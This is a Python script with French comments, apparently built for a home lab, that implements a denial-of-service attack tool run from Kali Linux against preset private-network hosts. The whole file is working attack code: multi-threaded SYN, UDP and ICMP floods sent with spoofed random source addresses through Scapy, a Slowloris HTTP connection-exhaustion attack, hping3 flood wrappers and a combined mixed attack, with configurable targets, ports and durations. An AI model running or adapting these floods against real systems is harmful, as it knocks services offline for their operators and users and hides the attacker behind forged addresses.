#!/usr/bin/env python3
"""
Scripts d'attaque DDoS pour Kali Linux
Adresses IP mises à jour:
- Ubuntu (Cible): 192.168.1.15
- Debian (Superviseur): 192.168.1.30
- Kali (Attaquant): 192.168.1.20
- Windows (Dashboard): 192.168.1.9
"""

import os
import sys
import time
import random
import threading
import subprocess
import argparse
import signal
import socket
from datetime import datetime
from scapy.all import *

# Configuration des cibles
TARGETS = {
    'ubuntu': {
        'ip': '192.168.1.15',
        'name': 'Ubuntu Target',
        'ports': [22, 80, 443, 53]
    },
    'windows': {
        'ip': '192.168.1.9', 
        'name': 'Windows Dashboard',
        'ports': [5000, 80, 443]
    }
}

# Configuration des attaques
ATTACK_CONFIG = {
    'default_target': 'ubuntu',
    'default_duration': 60,
    'packet_delay': 0.01,
    'threads': 10,
    'interface': 'ens33'  # À adapter selon votre interface
}

class DDoSAttacker:
    def __init__(self):
        self.running = True
        self.threads = []
        self.attack_stats = {
            'packets_sent': 0,
            'attacks_launched': 0,
            'start_time': None
        }
        
        # Gestionnaire de signal pour arrêt propre
        signal.signal(signal.SIGINT, self.signal_handler)
        signal.signal(signal.SIGTERM, self.signal_handler)
    
    def signal_handler(self, signum, frame):
        """Gestionnaire pour arrêt propre"""
        print(f"\n🛑 Signal {signum} reçu, arrêt des attaques...")
        self.running = False
        self.stop_all_attacks()
    
    def stop_all_attacks(self):
        """Arrêter toutes les attaques en cours"""
        self.running = False
        
        # Arrêter les threads
        for thread in self.threads:
            if thread.is_alive():
                thread.join(timeout=2)
        
        # Tuer les processus hping3 et autres
        try:
            subprocess.run(['sudo', 'pkill', '-f', 'hping3'], 
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            subprocess.run(['sudo', 'pkill', '-f', 'nmap'], 
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        except:
            pass
        
        print("✅ Toutes les attaques arrêtées")
    
    def get_target_info(self, target_name):
        """Récupérer les informations d'une cible"""
        if target_name in TARGETS:
            return TARGETS[target_name]
        else:
            print(f"❌ Cible inconnue: {target_name}")
            print(f"Cibles disponibles: {list(TARGETS.keys())}")
            return None
    
    def check_target_reachable(self, target_ip):
        """Vérifier qu'une cible est accessible"""
        try:
            result = subprocess.run(['ping', '-c', '1', '-W', '2', target_ip],
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            return result.returncode == 0
        except:
            return False
    
    def syn_flood_scapy(self, target_ip, target_port, duration, thread_id=0):
        """Attaque SYN Flood avec Scapy"""
        print(f"🔥 Thread {thread_id}: SYN Flood vers {target_ip}:{target_port}")
        
        end_time = time.time() + duration
        packets_sent = 0
        
        while self.running and time.time() < end_time:
            try:
                # Créer paquet SYN avec IP source aléatoire
                src_ip = ".".join(map(str, (random.randint(1, 254) for _ in range(4))))
                src_port = random.randint(1024, 65535)
                
                packet = IP(src=src_ip, dst=target_ip) / \
                        TCP(sport=src_port, dport=target_port, flags="S")
                
                send(packet, verbose=0, iface=ATTACK_CONFIG['interface'])
                packets_sent += 1
                self.attack_stats['packets_sent'] += 1
                
                if ATTACK_CONFIG['packet_delay'] > 0:
                    time.sleep(ATTACK_CONFIG['packet_delay'])
                    
            except Exception as e:
                if self.running:
                    print(f"Erreur SYN flood thread {thread_id}: {e}")
                break
        
        print(f"✅ Thread {thread_id}: {packets_sent} paquets SYN envoyés")
    
    def udp_flood_scapy(self, target_ip, target_port, duration, thread_id=0):
        """Attaque UDP Flood avec Scapy"""
        print(f"🔥 Thread {thread_id}: UDP Flood vers {target_ip}:{target_port}")
        
        end_time = time.time() + duration
        packets_sent = 0
        
        while self.running and time.time() < end_time:
            try:
                # Créer paquet UDP avec données aléatoires
                src_ip = ".".join(map(str, (random.randint(1, 254) for _ in range(4))))
                src_port = random.randint(1024, 65535)
                
                # Payload aléatoire
                payload = "A" * random.randint(50, 1000)
                
                packet = IP(src=src_ip, dst=target_ip) / \
                        UDP(sport=src_port, dport=target_port) / \
                        Raw(load=payload)
                
                send(packet, verbose=0, iface=ATTACK_CONFIG['interface'])
                packets_sent += 1
                self.attack_stats['packets_sent'] += 1
                
                if ATTACK_CONFIG['packet_delay'] > 0:
                    time.sleep(ATTACK_CONFIG['packet_delay'])
                    
            except Exception as e:
                if self.running:
                    print(f"Erreur UDP flood thread {thread_id}: {e}")
                break
        
        print(f"✅ Thread {thread_id}: {packets_sent} paquets UDP envoyés")
    
    def icmp_flood_scapy(self, target_ip, duration, thread_id=0):
        """Attaque ICMP Flood avec Scapy"""
        print(f"🔥 Thread {thread_id}: ICMP Flood vers {target_ip}")
        
        end_time = time.time() + duration
        packets_sent = 0
        
        while self.running and time.time() < end_time:
            try:
                # Créer paquet ICMP avec IP source aléatoire
                src_ip = ".".join(map(str, (random.randint(1, 254) for _ in range(4))))
                
                packet = IP(src=src_ip, dst=target_ip) / \
                        ICMP(type=8, code=0) / \
                        Raw(load="A" * random.randint(50, 500))
                
                send(packet, verbose=0, iface=ATTACK_CONFIG['interface'])
                packets_sent += 1
                self.attack_stats['packets_sent'] += 1
                
                if ATTACK_CONFIG['packet_delay'] > 0:
                    time.sleep(ATTACK_CONFIG['packet_delay'])
                    
            except Exception as e:
                if self.running:
                    print(f"Erreur ICMP flood thread {thread_id}: {e}")
                break
        
        print(f"✅ Thread {thread_id}: {packets_sent} paquets ICMP envoyés")
    
    def slowloris_attack(self, target_ip, target_port=80, duration=300):
        """Attaque Slowloris HTTP"""
        print(f"🐌 Slowloris vers {target_ip}:{target_port}")
        
        sockets = []
        end_time = time.time() + duration
        
        # Créer des connexions initiales
        for _ in range(100):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(4)
                sock.connect((target_ip, target_port))
                
                # Envoyer en-tête HTTP partiel
                sock.send(b"GET / HTTP/1.1\r\n")
                sock.send(f"Host: {target_ip}\r\n".encode())
                sock.send(b"Connection: keep-alive\r\n")
                
                sockets.append(sock)
            except:
                continue
        
        print(f"📊 {len(sockets)} connexions Slowloris établies")
        
        # Maintenir les connexions ouvertes
        while self.running and time.time() < end_time:
            for sock in sockets[:]:
                try:
                    sock.send(b"X-a: b\r\n")
                except:
                    sockets.remove(sock)
            
            time.sleep(10)  # Envoyer des données toutes les 10 secondes
        
        # Fermer toutes les connexions
        for sock in sockets:
            try:
                sock.close()
            except:
                pass
        
        print(f"✅ Slowloris terminé: {len(sockets)} connexions fermées")
    
    def hping3_attack(self, target_ip, target_port, attack_type="syn", duration=60):
        """Attaque avec hping3 (plus rapide pour certains types)"""
        print(f"⚡ hping3 {attack_type.upper()} flood vers {target_ip}:{target_port}")
        
        # Construire la commande hping3
        if attack_type == "syn":
            cmd = [
                'sudo', 'hping3',
                '-S',  # SYN flood
                '-p', str(target_port),
                '--flood',
                '--rand-source',
                target_ip
            ]
        elif attack_type == "udp":
            cmd = [
                'sudo', 'hping3',
                '-2',  # UDP mode
                '-p', str(target_port),
                '--flood', 
                '--rand-source',
                target_ip
            ]
        elif attack_type == "icmp":
            cmd = [
                'sudo', 'hping3',
                '-1',  # ICMP mode
                '--flood',
                '--rand-source', 
                target_ip
            ]
        else:
            print(f"❌ Type d'attaque hping3 inconnu: {attack_type}")
            return
        
        try:
            # Exécuter hping3 avec timeout
            print(f"Commande: {' '.join(cmd)}")
            process = subprocess.Popen(cmd, stdout=subprocess.PIPE, 
                                     stderr=subprocess.PIPE)
            
            # Attendre la durée spécifiée
            time.sleep(duration)
            
            # Arrêter hping3
            process.terminate()
            try:
                process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                process.kill()
                process.wait()
            
            print(f"✅ hping3 {attack_type} terminé après {duration}s")
            
        except Exception as e:
            print(f"❌ Erreur hping3: {e}")
    
    def mixed_attack(self, target_ip, duration=120):
        """Attaque mixte combinant plusieurs types"""
        print(f"🌪️  Attaque mixte vers {target_ip} pendant {duration}s")
        
        self.attack_stats['start_time'] = time.time()
        target_info = None
        
        # Trouver les informations de la cible
        for target_name, info in TARGETS.items():
            if info['ip'] == target_ip:
                target_info = info
                break
        
        if not target_info:
            target_info = {'ports': [80, 443, 22, 53]}
        
        # Diviser la durée entre différents types d'attaque
        attack_duration = duration // 4
        
        threads = []
        
        # 1. SYN Flood sur port 80
        for i in range(3):
            t = threading.Thread(target=self.syn_flood_scapy, 
                               args=(target_ip, 80, attack_duration, f"SYN-{i}"))
            threads.append(t)
        
        # 2. UDP Flood sur port 53 (DNS)
        for i in range(2):
            t = threading.Thread(target=self.udp_flood_scapy,
                               args=(target_ip, 53, attack_duration, f"UDP-{i}"))
            threads.append(t)
        
        # 3. ICMP Flood
        for i in range(2):
            t = threading.Thread(target=self.icmp_flood_scapy,
                               args=(target_ip, attack_duration, f"ICMP-{i}"))
            threads.append(t)
        
        # Démarrer tous les threads
        for t in threads:
            t.start()
            time.sleep(0.1)  # Petit délai entre les démarrages
        
        # Attendre que tous les threads se terminent
        for t in threads:
            t.join()
        
        # 4. Terminer avec Slowloris si cible web
        if 80 in target_info['ports']:
            self.slowloris_attack(target_ip, 80, attack_duration)
        
        print(f"✅ Attaque mixte terminée: {self.attack_stats['packets_sent']} paquets envoyés")
    
    def launch_attack(self, attack_type, target_name, duration, port=None):
        """Lancer une attaque spécifique"""
        target_info = self.get_target_info(target_name)
        if not target_info:
            return False
        
        target_ip = target_info['ip']
        
        # Vérifier la connectivité
        if not self.check_target_reachable(target_ip):
            print(f"⚠️  Attention: {target_info['name']} ({target_ip}) non accessible")
            response = input("Continuer quand même? (y/N): ")
            if response.lower() != 'y':
                return False
        
        print(f"🎯 Cible: {target_info['name']} ({target_ip})")
        print(f"⏱️  Durée: {duration} secondes")
        print(f"🔥 Type: {attack_type.upper()}")
        
        self.attack_stats['attacks_launched'] += 1
        self.attack_stats['start_time'] = time.time()
        
        if attack_type == "syn":
            target_port = port or target_info['ports'][0]
            threads = []
            
            for i in range(ATTACK_CONFIG['threads']):
                t = threading.Thread(target=self.syn_flood_scapy,
                                   args=(target_ip, target_port, duration, i))
                threads.append(t)
                t.start()
            
            for t in threads:
                t.join()
        
        elif attack_type == "udp":
            target_port = port or 53
            threads = []
            
            for i in range(ATTACK_CONFIG['threads']):
                t = threading.Thread(target=self.udp_flood_scapy,
                                   args=(target_ip, target_port, duration, i))
                threads.append(t)
                t.start()
            
            for t in threads:
                t.join()
        
        elif attack_type == "icmp":
            threads = []
            
            for i in range(ATTACK_CONFIG['threads']):
                t = threading.Thread(target=self.icmp_flood_scapy,
                                   args=(target_ip, duration, i))
                threads.append(t)
                t.start()
            
            for t in threads:
                t.join()
        
        elif attack_type == "slowloris":
            target_port = port or 80
            self.slowloris_attack(target_ip, target_port, duration)
        
        elif attack_type == "mixed":
            self.mixed_attack(target_ip, duration)
        
        elif attack_type == "hping3-syn":
            target_port = port or target_info['ports'][0]
            self.hping3_attack(target_ip, target_port, "syn", duration)
        
        elif attack_type == "hping3-udp":
            target_port = port or 53
            self.hping3_attack(target_ip, target_port, "udp", duration)
        
        elif attack_type == "hping3-icmp":
            self.hping3_attack(target_ip, 0, "icmp", duration)
        
        else:
            print(f"❌ Type d'attaque inconnu: {attack_type}")
            return False
        
        # Afficher les statistiques
        elapsed_time = time.time() - self.attack_stats['start_time']
        pps = self.attack_stats['packets_sent'] / elapsed_time if elapsed_time > 0 else 0
        
        print(f"\n📊 Statistiques d'attaque:")
        print(f"   • Durée: {elapsed_time:.1f}s")
        print(f"   • Paquets envoyés: {self.attack_stats['packets_sent']}")
        print(f"   • Débit: {pps:.1f} pps")
        
        return True

def main():
    parser = argparse.ArgumentParser(description='Outils d\'attaque DDoS - Kali Linux')
    parser.add_argument('--target', choices=list(TARGETS.keys()), 
                       default=ATTACK_CONFIG['default_target'],
                       help='Cible à attaquer')
    parser.add_argument('--attack', choices=[
        'syn', 'udp', 'icmp', 'slowloris', 'mixed',
        'hping3-syn', 'hping3-udp', 'hping3-icmp'
    ], default='syn', help='Type d\'attaque')
    parser.add_argument('--duration', type=int, 
                       default=ATTACK_CONFIG['default_duration'],
                       help='Durée d\'attaque (secondes)')
    parser.add_argument('--port', type=int, help='Port cible spécifique')
    parser.add_argument('--threads', type=int, 
                       default=ATTACK_CONFIG['threads'],
                       help='Nombre de threads')
    parser.add_argument('--list-targets', action='store_true',
                       help='Lister les cibles disponibles')
    parser.add_argument('--test-connectivity', action='store_true',
                       help='Tester la connectivité vers les cibles')
    
    args = parser.parse_args()
    
    if args.list_targets:
        print("🎯 Cibles disponibles:")
        for name, info in TARGETS.items():
            print(f"   • {name}: {info['name']} ({info['ip']})")
            print(f"     Ports: {info['ports']}")
        return 0
    
    attacker = DDoSAttacker()
    
    if args.test_connectivity:
        print("🔍 Test de connectivité...")
        for name, info in TARGETS.items():
            if attacker.check_target_reachable(info['ip']):
                print(f"✅ {info['name']} ({info['ip']}): OK")
            else:
                print(f"❌ {info['name']} ({info['ip']}): ÉCHEC")
        return 0
    
    # Mise à jour configuration
    ATTACK_CONFIG['threads'] = args.threads
    
    print("🔥 Kali DDoS Attack System")
    print(f"📍 Attaquant: 192.168.1.20")
    print("=" * 50)
    
    try:
        success = attacker.launch_attack(args.attack, args.target, 
                                       args.duration, args.port)
        if success:
            print("✅ Attaque terminée avec succès")
            return 0
        else:
            print("❌ Échec de l'attaque")
            return 1
    except KeyboardInterrupt:
        print("\n🛑 Attaque interrompue par l'utilisateur")
        attacker.stop_all_attacks()
        return 0
    except Exception as e:
        print(f"❌ Erreur critique: {e}")
        attacker.stop_all_attacks()
        return 1

if __name__ == '__main__':
    if os.geteuid() != 0:
        print("❌ Ce script nécessite les privilèges root")
        print("Exécutez avec: sudo python3 kali_attack_scripts.py")
        sys.exit(1)
    
    sys.exit(main())